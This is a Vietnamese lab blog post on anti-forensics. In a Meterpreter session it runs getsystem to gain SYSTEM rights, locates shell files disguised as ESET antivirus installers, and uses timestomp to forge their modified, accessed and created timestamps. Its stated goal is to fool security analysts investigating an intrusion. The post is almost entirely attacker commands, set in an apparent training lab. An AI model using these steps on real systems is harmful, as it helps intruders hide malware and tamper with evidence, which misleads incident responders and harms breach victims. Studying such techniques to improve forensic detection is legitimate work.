---
title: LAB EC5 - Chỉnh sửa chứng cứ để qua mặt Security Analyst điều tra
date: 2021-11-22
category: LEGAL-HACKING
excerpt: timestomp c:\\\\wamp\\www\\\\uploads\\\\test.txt -v
cover: /images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-10.png
draft: false
---
getsystem

timestomp h

pwd

ls

timestomp c:\\\\wamp\\www\\\\uploads\\\\test.txt -v

timestomp c:\\\\wamp\\www\\\\uploads\\\\test.txt -m '5/5/2005 1:1:1'

Trong bài hướng dẫn này chúng ta sẽ tìm hiểu cách sửa chứng cứ để qua mặt Secutity Analyst:

Đứng trong meterpreter đảm bảo được quyền cao nhất:

meterpreter > getsystem

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh.png)

meterpreter > cd c:\\\\

meterpreter > ls

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-1.png)

meterpreter > cd Users

meterpreter > ls

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-2.png)

meterpreter > cd vagrant

meterpreter > dir

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-3.png)

meterpreter > cd Desktop

meterpreter > dir

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-4.png)

Đã thấy được shell mà chúng ta muốn sửa:

2021-06-15 03:55:45 -0400  eset\_nod32.exe

2021-06-14 23:28:18 -0400  eset\_nod32\_antivirus\_live\_installer.exe

Chúng ta sẽ sửa lại ngày giờ của chúng:

Cách 1:

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32.exe -f c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-5.png)

Cách 2:

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -v

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-6.png)

File có 3 thuộc tính chúng ta sẽ đổi nó:

 Đổi: Modified

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -m '9/9/2009 1:1:1'

Dùng lệnh để xem lại:

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -v

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-7.png)

Đổi: Accessed

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -a '9/9/2009 1:1:1'

Dùng lệnh để xem lại: meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -v

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-8.png)

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-9.png)

Đổi: Created      

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -c '9/9/2009 1:1:1'

Dùng lệnh để xem lại:

meterpreter > timestomp c:\\\\Users\\\\vagrant\\\\Desktop\\\\eset\_nod32\_antivirus\_live\_installer.exe -v

![](/images/lab-ec5-chinh-sua-chung-cu-de-qua-mat-security-analyst-dieu-tra-anh-10.png)
